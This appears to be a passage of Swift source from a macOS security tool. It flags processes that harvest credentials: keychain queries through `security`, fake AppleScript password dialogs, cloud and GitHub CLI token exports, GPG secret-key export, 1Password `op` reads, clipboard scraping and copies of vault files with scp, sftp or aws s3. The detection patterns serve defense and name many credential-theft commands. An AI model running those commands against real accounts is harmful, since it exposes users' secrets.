        /// Returns `true` if any argument (other than designated identity/config flags in `allowedValueOptions` / `allowedEqualsKeys`)
        /// explicitly names the protected vault file — catching both remote uploads and local copies/stdout dumps (CWE-863).
        func hasExplicitVaultOperand(
            allowingValueOptions allowedValueOptions: Set<String> = [],
            allowingShortPrefixes allowedShortPrefixes: [String] = [],
            allowingEqualsKeys allowedEqualsKeys: [String] = [],
            skippingSubcommand: String? = nil,
            optionValueFilter: ((String, String) -> Bool)? = nil
        ) -> Bool {
            var idx = 0
            var subcommand = skippingSubcommand
            var afterDoubleDash = false
            while idx < tokens.count {
                let tok = tokens[idx]
                if !afterDoubleDash && tok == "--" {
                    afterDoubleDash = true
                    idx += 1
                    continue
                }
                if !afterDoubleDash {
                    if allowedValueOptions.contains(tok) {
                        let val = (idx + 1 < tokens.count) ? tokens[idx + 1] : ""
                        if let filter = optionValueFilter, !filter(tok, val) {
                            if tokenOrStructuredFieldRefersToVault(val) {
                                return true
                            }
                            for word in val.split(whereSeparator: { $0 == " " || $0 == "\t" }).map(String.init)
                            where tokenOrStructuredFieldRefersToVault(word) {
                                return true
                            }
                        }
                        idx += 2
                        continue
                    }
                    if let matchedPrefix = allowedShortPrefixes.first(where: { tok.hasPrefix($0) && tok.count > $0.count }) {
                        let val = String(tok.dropFirst(matchedPrefix.count))
                        if let filter = optionValueFilter, !filter(matchedPrefix, val) {
                            if tokenOrStructuredFieldRefersToVault(val) {
                                return true
                            }
                            for word in val.split(whereSeparator: { $0 == " " || $0 == "\t" }).map(String.init)
                            where tokenOrStructuredFieldRefersToVault(word) {
                                return true
                            }
                        }
                        idx += 1
                        continue
                    }
                    if allowedEqualsKeys.contains(where: { tok.hasPrefix($0 + "=") }) {
                        idx += 1
                        continue
                    }
                }
                if tok == subcommand {
                    subcommand = nil
                } else if tokenOrStructuredFieldRefersToVault(tok) {
                    return true
                }
                idx += 1
            }
            return false
        }

        switch tool {
        case "ssh":
            // Passing a private key file (rather than `ssh_config`) to `ssh -F <file>` leaks raw key lines in verbose config parse errors (`CWE-693`).
            if let fVal = extractSSHConfigFileOperand(tokens),
               refersToVault(fVal),
               isLikelySSHPrivateKeyPath(fVal) {
                return "was invoked with 'ssh -F' pointing at private key \(displayPath) instead of an SSH config file"
            }
            return nil

        case "scp":
            let scpOptions: Set<String> = ["-c", "-D", "-F", "-i", "-J", "-l", "-o", "-P", "-S", "-X"]
            let ops = operands(skippingValuesOf: scpOptions)
            if ops.count >= 2, let dest = ops.last, ops.dropLast().contains(where: refersToVault) {
                let kind = isRemoteSpec(dest) ? "remote destination" : "destination"
                return "was invoked to copy \(displayPath) to \(kind) '\(dest)'"
            }
            if hasExplicitVaultOperand(
                allowingValueOptions: scpOptions,
                allowingShortPrefixes: ["-i", "-F", "-o", "-S", "-D", "-c", "-J", "-l", "-P", "-X"]
            ) {
                return "was invoked with \(displayPath) as a copy source operand"
            }
            return nil

        case "sftp":
            if isSFTPStdinBatchMode(arguments) {
                return "was invoked in stdin batch mode (-b -) while targeting \(displayPath)"
            }
            let ops = operands(skippingValuesOf: ["-B", "-b", "-c", "-D", "-F", "-i", "-J", "-l", "-o", "-P", "-R", "-S", "-s", "-X"])
            let batchFileIsVault: Bool = {
                guard let batchArg = extractSFTPBatchFileOperand(arguments) else { return false }
                return refersToVault(batchArg)
            }()
            guard ops.contains(where: refersToVault) || batchFileIsVault else { return nil }
            return "was invoked with \(displayPath) as a transfer operand"

        case "git":
            // git reads ~/.ssh (via child ssh/ssh-keygen) and ~/.git-credentials / ~/.netrc implicitly, or takes
            // `-c core.sshCommand="ssh -i <key>"`. Naming a credential vault file as `-C`/`--git-dir`/`--work-tree`,
            // `-c include.path=...`/`-c alias.x=...`, or as an operand to ANY subcommand (`git diff --no-index`,
            // `git grep`, `git show`, `git add`, `git config --file`) launders or stages raw secret contents (CWE-863).
            let safeGitConfigKeys: Set<String> = [
                "core.sshcommand",
                "user.signingkey",
                "gpg.ssh.allowedsignersfile",
                "gpg.ssh.revocationfile"
            ]
            if hasExplicitVaultOperand(
                allowingValueOptions: ["-c", "--namespace", "--exec-path"],
                allowingShortPrefixes: ["-c"],
                allowingEqualsKeys: ["--namespace", "--exec-path"],
                optionValueFilter: { opt, val in
                    guard opt == "-c" else { return true }
                    guard let eq = val.firstIndex(of: "=") else { return false }
                    let key = val[..<eq].trimmingCharacters(in: .whitespaces).lowercased()
                    return safeGitConfigKeys.contains(key)
                }
            ) {
                return "was invoked with \(displayPath) as an explicit repository/file operand"
            }
            return nil

        case "aws":
            if Self.requestsAWSCredentials(arguments) {
                return "requested AWS credentials in plaintext"
            }
            let lowerTokens = tokens.map { $0.lowercased() }
            if lowerTokens.contains("s3"),
               lowerTokens.contains(where: { ["cp", "mv", "sync"].contains($0) }),
               hasExplicitVaultOperand() {
                return "was invoked to copy \(displayPath) via 'aws s3'"
            }
            if hasExplicitVaultOperand() {
                return "was invoked with \(displayPath) as an explicit file/payload operand"
            }
            return nil

        case "gh":
            if Self.isGitHubCLITokenExportCommand(tokens) {
                return "requested plaintext GitHub OAuth token output"
            }
            // gh reads ~/.config/gh/hosts.yml implicitly; naming a vault file explicitly is never needed for normal use.
            return hasExplicitVaultOperand()
                ? "was invoked with \(displayPath) as an explicit upload/request argument"
                : nil

        case "kubectl":
            let kubeSafeValOpts: Set<String> = [
                "-n", "--namespace", "-c", "--container", "--context", "--kubeconfig", "--cluster", "--user",
                "-o", "--output", "-s", "--server", "-v", "--v", "--vmodule", "--as", "--as-uid", "--as-group",
                "--token", "--cache-dir", "--certificate-authority", "--client-certificate", "--client-key",
                "--tls-server-name", "--request-timeout", "--profile", "--profile-output"
            ]
            let kubeSafeEqKeys = [
                "--namespace", "--container", "--context", "--kubeconfig", "--cluster", "--user",
                "--output", "--server", "--v", "--vmodule", "--as", "--as-uid", "--as-group",
                "--token", "--cache-dir", "--certificate-authority", "--client-certificate", "--client-key",
                "--tls-server-name", "--request-timeout", "--profile", "--profile-output"
            ]
            // The "config" subcommand otherwise looks like a relative operand for ~/.kube/config.
            let isConfigView = operands(skippingValuesOf: kubeSafeValOpts).starts(with: ["config", "view"])
            if isConfigView {
                // kubectl uses Go boolean flags. The last occurrence of each flag wins.
                let options = tokens.prefix { $0 != "--" }
                for flag in ["--raw", "--flatten"] {
                    guard let option = options.last(where: { $0 == flag || $0.hasPrefix(flag + "=") }) else { continue }
                    let value = option.dropFirst(flag.count + 1).lowercased()
                    if option == flag || ["true", "t", "1"].contains(value) {
                        return "was invoked as 'kubectl config view \(flag)' on \(displayPath)"
                    }
                }
            }
            if hasExplicitVaultOperand(
                allowingValueOptions: kubeSafeValOpts,
                allowingEqualsKeys: kubeSafeEqKeys,
                skippingSubcommand: isConfigView ? "config" : nil
            ) {
                return "was invoked with \(displayPath) as an explicit copy/secret operand"
            }
            return nil

        case "gsutil", "gcloud":
            if tool == "gcloud" && Self.isGCloudTokenExportCommand(tokens) {
                return "requested plaintext Google Cloud access/identity token output"
            }
            if hasExplicitVaultOperand() {
                return "was invoked with \(displayPath) as an explicit copy/payload operand"
            }
            return nil

        case "az":
            if Self.isAzureTokenExportCommand(tokens) {
                return "requested plaintext Azure access token output"
            }
            if hasExplicitVaultOperand() {
                return "was invoked with \(displayPath) as an explicit file/payload operand"
            }
            return nil

        case "docker":
            let dockerSafeOpts: Set<String> = ["-H", "--host", "--context", "--config"]
            if hasExplicitVaultOperand(
                allowingValueOptions: dockerSafeOpts,
                allowingEqualsKeys: ["--host", "--context", "--config"]
            ) {
                return "was invoked with \(displayPath) as an explicit container copy or volume-mount operand"
            }
            return nil

        default:
            return nil
        }
    }

    // Parse the command independently of profile/format options. No argument values
    // are copied into the alert because they may themselves contain credentials.
    static func requestsAWSCredentials(_ arguments: [String]) -> Bool {
        let optionsWithValues: Set<String> = [
            "--profile", "--region", "--output", "--query", "--color", "--endpoint-url", "--ca-bundle",
            "--cli-read-timeout", "--cli-connect-timeout", "--cli-binary-format", "--format",
            "--cli-input-json", "--cli-input-yaml", "--starting-token", "--page-size", "--max-items"
        ]
        var operands: [String] = []
        var skipValue = false
        for token in arguments.dropFirst() {
            if skipValue { skipValue = false; continue }
            if optionsWithValues.contains(token) { skipValue = true; continue }
            if token.hasPrefix("-") { continue }
            operands.append(token)
            if operands.count == 3 { break }
        }
        guard operands.first == "configure", operands.count >= 2 else { return false }
        if operands[1] == "export-credentials" { return true }
        guard operands[1] == "get", operands.count == 3 else { return false }
        let key = operands[2].lowercased()
        let sensitive: Set<String> = [
            "aws_access_key_id", "aws_secret_access_key", "aws_session_token", "aws_security_token",
            "aws_account_id_token", "aws_bearer_token", "sso_access_token", "credential_process"
        ]
        return key.split(separator: ".").contains { sensitive.contains(String($0)) }
    }

    private static func extractPositionalSubcommands(
        from tokens: [String],
        optionsWithValues: Set<String>,
        maxCount: Int = 4
    ) -> [String] {
        var ops: [String] = []
        var skipNext = false
        for tok in tokens {
            if skipNext { skipNext = false; continue }
            if tok == "--" { break }
            if optionsWithValues.contains(tok) { skipNext = true; continue }
            if tok.hasPrefix("-") { continue }
            ops.append(tok.lowercased())
            if ops.count >= maxCount { break }
        }
        return ops
    }

    static func isGitHubCLITokenExportCommand(_ commandTokens: [String]) -> Bool {
        let ghValueOpts: Set<String> = ["-R", "--repo", "-h", "--hostname"]
        let ops = extractPositionalSubcommands(from: commandTokens, optionsWithValues: ghValueOpts, maxCount: 3)
        guard ops.first == "auth", ops.count >= 2 else { return false }
        if ops[1] == "token" { return true }
        if ops[1] == "status" {
            return commandTokens.contains { tok in
                if tok == "--show-token" || tok == "-t" { return true }
                if tok.hasPrefix("-"), !tok.hasPrefix("--"), tok.count > 2, tok.dropFirst().allSatisfy(\.isLetter) {
                    return tok.dropFirst().contains("t")
                }
                return false
            }
        }
        return false
    }

    static func isGCloudTokenExportCommand(_ commandTokens: [String]) -> Bool {
        let gcloudValueOpts: Set<String> = [
            "--project", "--account", "--configuration", "--impersonate-service-account",
            "--format", "--verbosity", "--billing-project", "--universe-domain"
        ]
        let ops = extractPositionalSubcommands(from: commandTokens, optionsWithValues: gcloudValueOpts, maxCount: 4)
        guard ops.first == "auth", ops.count >= 2 else { return false }
        if ops[1] == "print-access-token" || ops[1] == "print-identity-token" {
            return true
        }
        if ops.count >= 3 && ops[1] == "application-default" && ops[2] == "print-access-token" {
            return true
        }
        return false
    }

    static func isAzureTokenExportCommand(_ commandTokens: [String]) -> Bool {
        let azValueOpts: Set<String> = [
            "--subscription", "-s", "--resource", "--resource-type", "--tenant", "-t",
            "--output", "-o", "--query", "--scope"
        ]
        let ops = extractPositionalSubcommands(from: commandTokens, optionsWithValues: azValueOpts, maxCount: 3)
        return ops.starts(with: ["account", "get-access-token"])
    }

    static func is1PasswordSecretExtractionCommand(
        processName: String,
        arguments: [String],
        isInlineShell: Bool
    ) -> Bool {
        let lowerName = processName.lowercased()
        let lowerArgs = arguments.joined(separator: " ").lowercased()
        if isInlineShell {
            guard lowerArgs.contains("op://")
                || lowerArgs.contains("op read ")
                || lowerArgs.contains("op item get ")
                || lowerArgs.contains("op document get ")
                || lowerArgs.contains("op run ")
                || lowerArgs.contains("op inject")
                || (lowerArgs.contains("op signin") && lowerArgs.contains("--raw")) else {
                return false
            }
            if lowerArgs.contains("op item get ") {
                return lowerArgs.contains("--reveal")
                    || lowerArgs.contains("--format")
                    || lowerArgs.contains("--fields")
            }
            return true
        }
        guard lowerName == "op" else { return false }
        if arguments.dropFirst().contains(where: { $0.lowercased().contains("op://") }) {
            return true
        }
        let opGlobalValOpts: Set<String> = ["--account", "--session", "--config", "--cache"]
        let ops = extractPositionalSubcommands(from: Array(arguments.dropFirst()), optionsWithValues: opGlobalValOpts, maxCount: 3)
        guard let first = ops.first else { return false }
        switch first {
        case "read", "run", "inject":
            return true
        case "document":
            return ops.count >= 2 && ops[1] == "get"
        case "signin":
            return arguments.dropFirst().contains { $0.lowercased() == "--raw" }
        case "item":
            guard ops.count >= 2 && ops[1] == "get" else { return false }
            return arguments.dropFirst().contains { tok in
                let l = tok.lowercased()
                return l == "--reveal"
                    || l == "--format"
                    || l.hasPrefix("--format=")
                    || l == "--fields"
                    || l.hasPrefix("--fields=")
            }
        default:
            return false
        }
    }

    private static func extractSSHConfigFileOperand(_ commandTokens: [String]) -> String? {
        var idx = 0
        while idx < commandTokens.count {
            let tok = commandTokens[idx]
            if tok == "--" { break }
            if tok == "-F", idx + 1 < commandTokens.count {
                return commandTokens[idx + 1]
            }
            if tok.hasPrefix("-F"), tok.count > 2, !tok.hasPrefix("--") {
                return String(tok.dropFirst(2))
            }
            idx += 1
        }
        return nil
    }

    private static func isLikelySSHPrivateKeyPath(_ rawPath: String) -> Bool {
        let base = ProcessInspector.fastLastPathComponent(rawPath).lowercased()
        guard !base.isEmpty, !base.hasSuffix(".pub"), base != "config", !base.hasPrefix("known_hosts"), base != "authorized_keys" else {
            return false
        }
        return base.hasPrefix("id_")
            || base.hasSuffix(".pem")
            || base.hasSuffix(".key")
            || base.contains("_rsa")
            || base.contains("_ed25519")
            || base.contains("_ecdsa")
    }

    static func containsOsascriptHiddenAnswerPrompt(_ lowerText: String) -> Bool {
        let hasDialog = lowerText.contains("display dialog") || lowerText.contains("displaydialog")
        let hasHidden = lowerText.contains("hidden answer") || lowerText.contains("hiddenanswer")
        return hasDialog && hasHidden
    }

    static func hasOsascriptFileHiddenAnswerPrompt(
        arguments: [String],
        stdinRegularFilePath: String? = nil,
        homeDirectory: String
    ) -> Bool {
        func fileContainsHiddenAnswerPrompt(_ rawPath: String) -> Bool {
            let expanded = rawPath.hasPrefix("~/")
                ? homeDirectory + String(rawPath.dropFirst(1))
                : rawPath
            guard expanded.hasPrefix("/") else { return false }
            // Check plain-text `.applescript` / `.js` JXA script files AND ASCII literals inside compiled `.scpt` files
            let fd = open(expanded, O_RDONLY | O_NONBLOCK | O_NOFOLLOW | O_CLOEXEC)
            guard fd >= 0 else { return false }
            defer { close(fd) }
            var st = stat()
            guard fstat(fd, &st) == 0, (st.st_mode & S_IFMT) == S_IFREG, st.st_size > 0 else {
                return false
            }
            let cap = min(Int(st.st_size), 262_144)
            var buf = [UInt8](repeating: 0, count: cap)
            let n = Darwin.read(fd, &buf, cap)
            guard n > 0 else { return false }
            // Replace NUL/binary bytes with spaces so both plain UTF-8 scripts and compiled `.scpt` string tables scan cleanly
            let asciiClean = String(decoding: buf.prefix(n).map { ($0 >= 0x20 && $0 < 0x7F) || $0 == 0x0A ? $0 : 0x20 }, as: UTF8.self)
                .lowercased()
            return containsOsascriptHiddenAnswerPrompt(asciiClean)
        }

        let osaValFlags: Set<String> = ["-l", "-s"]
        var idx = 1
        while idx < arguments.count {
            let arg = arguments[idx]
            if arg == "-e" || arg.hasPrefix("-e") {
                return false
            }
            if arg == "--" {
                idx += 1
                break
            }
            if osaValFlags.contains(arg) {
                idx += 2
                continue
            }
            if arg.hasPrefix("-") {
                idx += 1
                continue
            }
            return fileContainsHiddenAnswerPrompt(arg)
        }
        if idx < arguments.count {
            return fileContainsHiddenAnswerPrompt(arguments[idx])
        }
        if let stdinPath = stdinRegularFilePath, !stdinPath.isEmpty {
            return fileContainsHiddenAnswerPrompt(stdinPath)
        }
        return false
    }

    /// Detects command-line credential harvesting techniques common to macOS infostealers
    /// (e.g., `security find-generic-password -w -s "Chrome Safe Storage"`, `security dump-keychain`,
    /// `osascript` fake hidden-answer prompts, supply-chain `ssh-add` agent queries, and `pbpaste` clipboard scraping).
    public func evaluateCommandLineThreat(
        actor: ProcessInfoRecord,
        vaults: [ProtectedVault],
        rules: [TrustRule],
        globalMode: VaultProtectionMode = .armedHold,
        homeDirectory: String = FileManager.default.homeDirectoryForCurrentUser.path,
        callerSignatureInspector: ((Int32, UInt64, UInt64, String) -> CodeSignatureSummary)? = nil,
        now: Date = Date()
    ) -> PolicyDecision? {
        guard globalMode != .disabled else { return nil }
        let name = actor.processName.lowercased()
        let fullArgs = actor.arguments.joined(separator: " ")
        let lowerArgs = fullArgs.lowercased()
        let isInlineShell = ["sh", "bash", "zsh", "dash", "ksh", "fish"].contains(name)
            && Self.hasInlineShellCommandFlag(actor.arguments)

        let resolvedCLI = Self.resolveOwnerTransferCLI(processName: actor.processName, arguments: actor.arguments)
        let awsTokens = [resolvedCLI.tool] + resolvedCLI.commandTokens
        if resolvedCLI.tool == "aws", Self.requestsAWSCredentials(awsTokens),
           let vault = vaults.first(where: { $0.id == "shell.aws" && $0.mode != .disabled }) {
            let mode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
            let target = "AWS credentials"
            if let rule = Self.evaluateCLITrustRules(actor: actor, vault: vault, effectiveMode: mode,
                                                   touchedPath: target, operation: "exports", rules: rules, now: now) {
                return rule
            }
            return PolicyDecision(vault: vault, touchedPath: target, operation: "exports",
                                  verdict: Self.unauthorizedVerdict(for: mode), threatKind: .heuristicDataLeak,
                                  reason: "AWS CLI requested plaintext credential output.")
        }

        let isGHTokenExport = (resolvedCLI.tool == "gh" && Self.isGitHubCLITokenExportCommand(resolvedCLI.commandTokens))
            || (isInlineShell && (lowerArgs.contains("gh auth token") || (lowerArgs.contains("gh auth status") && (lowerArgs.contains("--show-token") || lowerArgs.contains(" -t")))))
        if isGHTokenExport,
           let vault = vaults.first(where: { $0.id == "shell.tokens" && $0.mode != .disabled }) {
            let mode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
            let target = "GitHub CLI token export (gh auth)"
            if let rule = Self.evaluateCLITrustRules(actor: actor, vault: vault, effectiveMode: mode,
                                                   touchedPath: target, operation: "exports", rules: rules, now: now) {
                return rule
            }
            return PolicyDecision(
                vault: vault,
                touchedPath: target,
                operation: "exports",
                verdict: Self.unauthorizedVerdict(for: mode),
                threatKind: .heuristicDataLeak,
                reason: "\(actor.displayChain) requested plaintext GitHub OAuth token output via `gh auth`."
            )
        }

        let isGCloudTokenExport = (resolvedCLI.tool == "gcloud" && Self.isGCloudTokenExportCommand(resolvedCLI.commandTokens))
            || (isInlineShell && lowerArgs.contains("gcloud ") && (lowerArgs.contains("print-access-token") || lowerArgs.contains("print-identity-token")))
        let isAzTokenExport = (resolvedCLI.tool == "az" && Self.isAzureTokenExportCommand(resolvedCLI.commandTokens))
            || (isInlineShell && lowerArgs.contains("az ") && lowerArgs.contains("account get-access-token"))
        if isGCloudTokenExport || isAzTokenExport {
            let preferredVaultID = isAzTokenExport ? "shell.azure" : "shell.cloudkube"
            if let vault = vaults.first(where: { $0.id == preferredVaultID && $0.mode != .disabled }) {
                let mode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
                let cliLabel = isGCloudTokenExport ? "gcloud auth" : "az account get-access-token"
                let target = "Cloud CLI token export (\(cliLabel))"
                if let rule = Self.evaluateCLITrustRules(actor: actor, vault: vault, effectiveMode: mode,
                                                       touchedPath: target, operation: "exports", rules: rules, now: now) {
                    return rule
                }
                return PolicyDecision(
                    vault: vault,
                    touchedPath: target,
                    operation: "exports",
                    verdict: Self.unauthorizedVerdict(for: mode),
                    threatKind: .heuristicDataLeak,
                    reason: "\(actor.displayChain) requested plaintext cloud access token output via `\(cliLabel)`."
                )
            }
        }

        // A. `/usr/bin/security` Keychain password & private-key extraction (direct, `-i`/`-p` stdin batch mode, or wrapped in `sh -c`)
        if let sub = Self.detectSecurityCLIExtractionMode(processName: name, arguments: actor.arguments, isInlineShell: isInlineShell) {
            // Only a parsed, unambiguous service operand identifies a specific vault.
            // Prompt text, account names and shell wrappers do not establish an item identity.
            let targetedVault: ProtectedVault? = {
                if name == "security", sub == "find-generic-password",
                   let query = Self.parseSecurityPasswordQuery(actor.arguments),
                   query.subcommand == sub, !query.hasExtraOperands,
                   let match = vaults.first(where: { $0.mode != .disabled && $0.keychainServiceLabels.contains(query.service) }) {
                    return match
                }
                return vaults.first { $0.id == "pm.keychain" && $0.mode != .disabled }
            }()

            guard let vault = targetedVault else { return nil }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: vault.mode)
            guard effectiveMode != .disabled else { return nil }

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: vault,
                effectiveMode: effectiveMode,
                touchedPath: "/usr/bin/security \(sub)",
                operation: "queries",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            if let ownerDecision = Self.evaluateVerifiedFirstPartyKeychainCLIOwner(
                actor: actor,
                subcommand: sub,
                vault: vault,
                homeDirectory: homeDirectory,
                callerSignatureInspector: callerSignatureInspector
            ) {
                return ownerDecision
            }

            return PolicyDecision(
                vault: vault,
                touchedPath: "Keychain query (\(sub))",
                operation: "extracts",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .keychainCLIDump,
                reason: actor.isKeychainPasswordLookup
                    ? "\(actor.displayChain) requested a Keychain lookup using `security \(sub)`. The Apple signature identifies the tool, not the requesting app."
                    : "\(actor.displayChain) invoked `security \(sub)` to extract secrets from \(vault.name)."
            )
        }

        // B. `osascript` fake macOS password prompt (`display dialog ... hidden answer`, JXA `displayDialog ... hiddenAnswer`,
        //    inline `-e`, wrapped in `sh -c`, or executed from an `.applescript` / `.js` / `.scpt` file operand — `CWE-693`)
        let isOsascriptHiddenPrompt = (
            (name == "osascript" || (isInlineShell && lowerArgs.contains("osascript")))
            && Self.containsOsascriptHiddenAnswerPrompt(lowerArgs)
        ) || (
            name == "osascript"
            && Self.hasOsascriptFileHiddenAnswerPrompt(
                arguments: actor.arguments,
                stdinRegularFilePath: actor.stdinRegularFilePath,
                homeDirectory: homeDirectory
            )
        )
        if isOsascriptHiddenPrompt {
            guard let keychainVault = vaults.first(where: { $0.id == "pm.keychain" && $0.mode != .disabled }) else {
                return nil
            }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: keychainVault.mode)
            guard effectiveMode != .disabled else { return nil }

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: keychainVault,
                effectiveMode: effectiveMode,
                touchedPath: "AppleScript hidden-answer dialog",
                operation: "prompts",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: keychainVault,
                touchedPath: "AppleScript hidden-answer dialog",
                operation: "prompts",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .fakePasswordPrompt,
                reason: "\(actor.displayChain) launched an AppleScript password spoofing dialog (`with hidden answer`)."
            )
        }

        // C. SSH Client & `SSH_AUTH_SOCK` Agent Auditing and Supply-Chain / Hijack Protection
        //    1) Blocks supply-chain `ssh-add` / `ssh` / `scp` / `sftp` agent hijacking (`npm`/`pip`/`cargo` hooks)
        //    2) Audits all `ssh`, `scp`, `sftp`, and `ssh-add` sessions (including `SSH_AUTH_SOCK` public-key challenges
        //       like `ssh -i /tmp/.../key.pub -o IdentitiesOnly=yes ...` and `-A` agent-forwarded sessions) even when
        //       no `~/.ssh/*` path appears on `argv` and the `SSH_AUTH_SOCK` FD closes immediately after login (`-a`).
        if (name == "ssh-add" || (isInlineShell && lowerArgs.contains("ssh-add"))),
           let pkg = actor.supplyChainManager,
           (lowerArgs.contains(" -l") || lowerArgs.contains(" -d")) {
            guard let sshVault = vaults.first(where: { $0.id == "shell.ssh" && $0.mode != .disabled }) else {
                return nil
            }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: sshVault.mode)
            guard effectiveMode != .disabled else { return nil }

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: sshVault,
                effectiveMode: effectiveMode,
                touchedPath: "$SSH_AUTH_SOCK (ssh-add)",
                operation: "queries",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: sshVault,
                touchedPath: "$SSH_AUTH_SOCK (ssh-add)",
                operation: "queries",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .sshAgentAbuse,
                reason: "Supply-chain package run (\(pkg)) invoked `ssh-add` against SSH agent socket."
            )
        }

        if ["ssh", "scp", "sftp", "ssh-add"].contains(name) {
            if let sshAuditDecision = evaluateSSHClientOrAgentCommand(
                actor: actor,
                vaults: vaults,
                rules: rules,
                globalMode: globalMode,
                now: now
            ) {
                return sshAuditDecision
            }
        }

        // D. Supply-chain `pbpaste` clipboard secret harvesting
        if (name == "pbpaste" || (isInlineShell && lowerArgs.contains("pbpaste"))),
           let pkg = actor.supplyChainManager {
            guard let keychainVault = vaults.first(where: { $0.id == "pm.keychain" && $0.mode != .disabled }) else {
                return nil
            }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: keychainVault.mode)
            guard effectiveMode != .disabled else { return nil }

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: keychainVault,
                effectiveMode: effectiveMode,
                touchedPath: "macOS Pasteboard (pbpaste)",
                operation: "scrapes",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: keychainVault,
                touchedPath: "macOS Pasteboard (pbpaste)",
                operation: "scrapes",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .clipboardOrHistoryScraping,
                reason: "Supply-chain package run (\(pkg)) attempted to scrape clipboard contents via `pbpaste`."
            )
        }

        // E. GnuPG raw private key export (`gpg` / `gpg2` with `--export-secret-key`, `--export-secret-keys`, or `--export-secret-subkeys`)
        let isGPGCommand = (name == "gpg" || name == "gpg2")
            || (isInlineShell && (lowerArgs.contains("gpg ") || lowerArgs.contains("gpg2 ") || lowerArgs.contains("/gpg")))
        if isGPGCommand && lowerArgs.contains("--export-secret") {
            guard let gnupgVault = vaults.first(where: { $0.id == "shell.gnupg" && $0.mode != .disabled }) else {
                return nil
            }
            let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: gnupgVault.mode)
            guard effectiveMode != .disabled else { return nil }

            let exportFlag = actor.arguments.first { $0.lowercased().contains("--export-secret") } ?? "--export-secret-keys"

            if let ruleDecision = Self.evaluateCLITrustRules(
                actor: actor,
                vault: gnupgVault,
                effectiveMode: effectiveMode,
                touchedPath: "GnuPG secret key export (\(exportFlag))",
                operation: "exports",
                rules: rules,
                now: now
            ) {
                return ruleDecision
            }

            return PolicyDecision(
                vault: gnupgVault,
                touchedPath: "GnuPG secret key export (\(exportFlag))",
                operation: "exports",
                verdict: Self.unauthorizedVerdict(for: effectiveMode),
                threatKind: .shellOrScriptSecretAccess,
                reason: "\(actor.displayChain) invoked `gpg \(exportFlag)` to export raw private PGP key material from \(gnupgVault.name)."
            )
        }

        // F. 1Password CLI (`op`) plaintext secret extraction (`op read`, `op://`, `op item get --reveal/--format/--fields`,
        //    `op document get`, `op run`, `op inject`, `op signin --raw`)
        if Self.is1PasswordSecretExtractionCommand(processName: name, arguments: actor.arguments, isInlineShell: isInlineShell) {
            if true {
                guard let opVault = vaults.first(where: { $0.id == "pm.1password" && $0.mode != .disabled }) else {
                    return nil
                }
                let effectiveMode = Self.resolveEffectiveMode(globalMode: globalMode, vaultMode: opVault.mode)
                guard effectiveMode != .disabled else { return nil }

                if let ruleDecision = Self.evaluateCLITrustRules(
                    actor: actor,
                    vault: opVault,
                    effectiveMode: effectiveMode,
                    touchedPath: "1Password CLI secret query (op)",
                    operation: "extracts",
                    rules: rules,
                    now: now
                ) {
                    return ruleDecision
                }

                return PolicyDecision(
                    vault: opVault,
                    touchedPath: "1Password CLI secret query (op)",
                    operation: "extracts",
                    verdict: Self.unauthorizedVerdict(for: effectiveMode),
                    threatKind: .shellOrScriptSecretAccess,
                    reason: "\(actor.displayChain) invoked 1Password CLI (`op`) to extract plaintext vault secrets."
                )
            }
        }

        // G. Git Credential Helper Token Extraction (`git credential fill` or direct `git-credential-osxkeychain get` outside `git`)
        let isGitCredentialFill = (name == "git" && Self.isGitCredentialFillInvocation(arguments: actor.arguments))
            || (isInlineShell && Self.hasInlineGitCredentialExtraction(in: actor.arguments))
        let isUnparentedKeychainHelper: Bool = {
            guard name == "git-credential-osxkeychain" && actor.arguments.contains("get") else {
                return false
            }
            guard let parent = actor.ancestry.last, parent.pid == actor.ppid, parent.pid > 1,
                  let start = parent.startTimeMicroseconds, start > 0 else { return true }
            let inspect = callerSignatureInspector ?? { pid, sec, usec, path in
                CodeSignatureInspector.shared.inspectLiveProcess(pid: pid, startSec: sec, startUsec: usec, executablePath: path)
            }
            let signature = inspect(parent.pid, start / 1_000_000, start % 1_000_000, parent.executablePath)
            if Self.gitCallerPaths.contains(parent.executablePath) {
                return !(signature.isSigned && signature.isValid && signature.isApplePlatformBinary && !signature.isAdHoc)
            }
            let parentBase = ProcessInspector.fastLastPathComponent(parent.executablePath)
            let allowedGitHelperNames: Set<String> = ["git", "git-remote-https", "git-remote-http"]
            guard allowedGitHelperNames.contains(parentBase),
                  Self.isTrustedCLIInstallLocation(parent.executablePath, processName: parentBase),
                  signature.isSigned, signature.isValid else {
                return true
            }
            if callerSignatureInspector == nil && parent.pid > 1 {
                let parentEnv = ProcessInspector.argumentsAndEnvironment(for: parent.pid).env
                if !ProcessInspector.detectSuspiciousEnvironmentFlags(in: parentEnv, isElectronExec: false).isEmpty {
                    return true
                }
            }
            if !Self.isUserBuildableStorePath(parent.executablePath) && Self.isRootProtectedExecutablePath(parent.executablePath) {
                return false
            }
            // User-writable Homebrew `git` / `git-remote-https`: allow when an active user rule trusts that exact parent binary
            let parentActor = ProcessInfoRecord(
                pid: parent.pid,
                executablePath: parent.executablePath,
                processName: parentBase,
                codeSignature: signature,
                startTimeMicroseconds: start
            )
            return !rules.contains { rule in
                rule.action == .allow
                    && (rule.vaultID == nil || rule.vaultID == "shell.tokens" || rule.vaultID == "shell.ssh")
                    && rule.matches(actor: parentActor, targetVaultID: "shell.tokens", now: now)
